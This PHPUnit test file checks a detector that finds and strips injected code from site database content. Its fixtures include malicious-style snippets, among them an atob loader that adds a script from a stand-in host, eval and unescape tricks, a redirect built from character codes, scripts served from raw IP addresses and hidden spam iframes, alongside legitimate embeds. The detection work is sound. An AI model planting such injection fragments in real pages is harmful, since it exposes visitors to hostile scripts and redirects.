<?php
declare(strict_types=1);

namespace Tests\Unit;

use DracoInsomnis\Guardia\Inject;
use PHPUnit\Framework\TestCase;

/** Code injected into the database (docs/adr/0004): what intrusions write is found, what sites embed is not. */
final class GuardiaInjectTest extends TestCase
{
    /** @return array<string, array{0: string, 1: string}> */
    public static function injected(): array
    {
        return [
            'eval' => ['<p>Hi</p><script>eval(function(p,a,c,k,e,d){return p}("x"))</script>', Inject::EVAL],
            'atob' => ['<script type="text/javascript">var s=document.createElement("script");s.src=atob("aHR0cHM6Ly9ldmlsLmV4YW1wbGUvai5qcw==");document.head.appendChild(s);</script>', Inject::DECODE],
            'document.write unescape' => ['<script>document.write(unescape("%3Cscript%20src%3D%22http%3A%2F%2Fx%22%3E"))</script>', Inject::DECODE],
            'decoded into a variable, then run' => ['<script>var c=atob("YWxlcnQoMSk=");new Function(c)();</script>', Inject::DECODE],
            'decoded into innerHTML' => ['<script>document.body.innerHTML = decodeURIComponent(atob("JTNDaW1nJTNF"));</script>', Inject::DECODE],
            'decoded into insertAdjacentHTML' => ["<script>document.body.insertAdjacentHTML('beforeend', atob('PGlmcmFtZT4='));</script>", Inject::DECODE],
            'decoded into setTimeout' => ['<script>setTimeout(unescape("%61%6C%65%72%74%28%31%29"), 10);</script>', Inject::DECODE],
            'decoded into a created script text' => ['<script>let k = atob("YWxlcnQoMSk="); const s = document.createElement(\'script\'); s.text = k; document.head.appendChild(s);</script>', Inject::DECODE],
            'char codes' => ['<script>var u=String.fromCharCode(104,116,116,112,115,58,47,47,101,118,105,108);location=u</script>', Inject::CHAR_CODES],
            'obfuscator' => ['<script>var _0x3f2a=["\x68\x72\x65\x66"];window[_0x3f2a[0]]="x";</script>', Inject::OBFUSCATED],
            'hex' => ['<script>var a="' . str_repeat('\x41', 25) . '";</script>', Inject::HEX],
            'ip source' => ['<script src="//185.12.34.56/jquery.min.js"></script>', Inject::IP_SOURCE],
            'ip source with port' => ["<script src='http://10.0.0.1:8080/a.js' async></script>", Inject::IP_SOURCE],
            'hidden iframe size' => ['<iframe src="https://spam.example/" width="1" height="1" frameborder="0"></iframe>', Inject::HIDDEN_IFRAME],
            'hidden iframe style' => ['<iframe src="https://spam.example/" style="display: none"></iframe>', Inject::HIDDEN_IFRAME],
            'hidden iframe visibility' => ['<iframe style="visibility:hidden;width:300px" src="https://x.example/"></iframe>', Inject::HIDDEN_IFRAME],
        ];
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('injected')]
    public function test_injected_code_is_found(string $html, string $rule): void
    {
        $hits = Inject::find($html);
        $this->assertCount(1, $hits);
        $this->assertSame($rule, $hits[0]['rule']);
        $this->assertStringContainsString($hits[0]['fragment'], $html);
    }

    /** @return array<string, array{0: string}> */
    public static function ordinary(): array
    {
        return [
            'google analytics' => ["<script async src=\"https://www.googletagmanager.com/gtag/js?id=G-ABC123\"></script>\n<script>window.dataLayer = window.dataLayer || [];function gtag(){dataLayer.push(arguments);}gtag('js', new Date());gtag('config', 'G-ABC123');</script>"],
            'youtube' => ['<iframe width="560" height="315" src="https://www.youtube.com/embed/abc" title="YouTube video player" frameborder="0" allowfullscreen></iframe>'],
            'vimeo 100%' => ['<iframe src="https://player.vimeo.com/video/1" width="100%" height="100" style="border:0"></iframe>'],
            'newsletter form' => ['<script charset="utf-8" type="text/javascript" src="//js.hsforms.net/forms/embed/v2.js"></script><script>hbspt.forms.create({region:"eu1",portalId:"123",formId:"x"});</script>'],
            'json-ld' => ['<script type="application/ld+json">{"@context":"https://schema.org","@type":"Organization","name":"X"}</script>'],
            'a word that contains eval' => ['<script>var medieval = 1; retrieval(medieval);</script>'],
            'text that talks about eval' => ['<p>Never use eval() in your code.</p>'],
            // Slider Revolution 7 on sant-francesc.eu (5-dic-2026): decodes an image address and only compares it.
            'slider decodes an image address' => ['<script>for(const o in t){let n=t[o].dataset.src;n&&s(atob(t[o].dataset.dbsrc),e)&&(i=_tpt.pickSrc({n1:n}))}const r=document.createElement("div");l&&(r.innerHTML=l);setTimeout(()=>_tpt.updateSlide(),50);</script>'],
            'decoded image address into an image' => ['<script>var img=document.createElement("img");img.src=atob("aHR0cHM6Ly94LmV4YW1wbGUvYS5qcGc=");document.body.appendChild(img);</script>'],
            'decoded text shown as text' => ['<script>var m=atob("SG9sYQ==");el.textContent=m;</script>'],
            'a 10px iframe' => ['<iframe src="https://x.example/" width="10" height="100"></iframe>'],
            'empty' => [''],
        ];
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('ordinary')]
    public function test_ordinary_embeds_are_left_alone(string $html): void
    {
        $this->assertSame([], Inject::find($html));
    }

    public function test_cleaning_takes_out_only_the_fragments(): void
    {
        $bad = '<script>eval("x")</script>';
        $html = '<p>Before</p>' . $bad . '<p>After</p><script async src="https://www.googletagmanager.com/gtag/js?id=G-1"></script>';
        $this->assertSame('<p>Before</p><p>After</p><script async src="https://www.googletagmanager.com/gtag/js?id=G-1"></script>', Inject::clean($html));
        $this->assertSame([], Inject::find((string) Inject::clean($html)));
    }

    public function test_widget_options_stay_valid_once_serialised_again(): void
    {
        $bad = '<iframe src="https://spam.example/" width="0" height="0"></iframe>';
        $widgets = [2 => ['title' => 'Hello', 'text' => '<p>Welcome</p>' . $bad, 'filter' => true], '_multiwidget' => 1];
        $hits = Inject::findDeep($widgets);
        $this->assertCount(1, $hits);
        $this->assertSame($bad, $hits[0]['fragment']);
        $clean = Inject::clean($widgets);
        $this->assertSame('<p>Welcome</p>', $clean[2]['text']);
        $this->assertSame('Hello', $clean[2]['title']);
        $this->assertSame($clean, unserialize(serialize($clean)));
        $this->assertSame([], Inject::findDeep($clean));
    }

    public function test_the_fingerprint_follows_the_fragments(): void
    {
        $a = Inject::find('<script>eval(1)</script><p>x</p>');
        $b = Inject::find('<p>other text</p><script>eval(1)</script>');
        $c = Inject::find('<script>eval(2)</script>');
        $this->assertSame(Inject::fingerprint($a), Inject::fingerprint($b), 'the text around does not matter');
        $this->assertNotSame(Inject::fingerprint($a), Inject::fingerprint($c));
        $this->assertSame([Inject::EVAL], Inject::rules($a));
    }

    public function test_several_findings_come_in_order(): void
    {
        $html = '<iframe src="https://a.example/" width="0" height="0"></iframe><p>x</p><script>eval(1)</script>';
        $this->assertSame([Inject::HIDDEN_IFRAME, Inject::EVAL], array_column(Inject::find($html), 'rule'));
    }
}
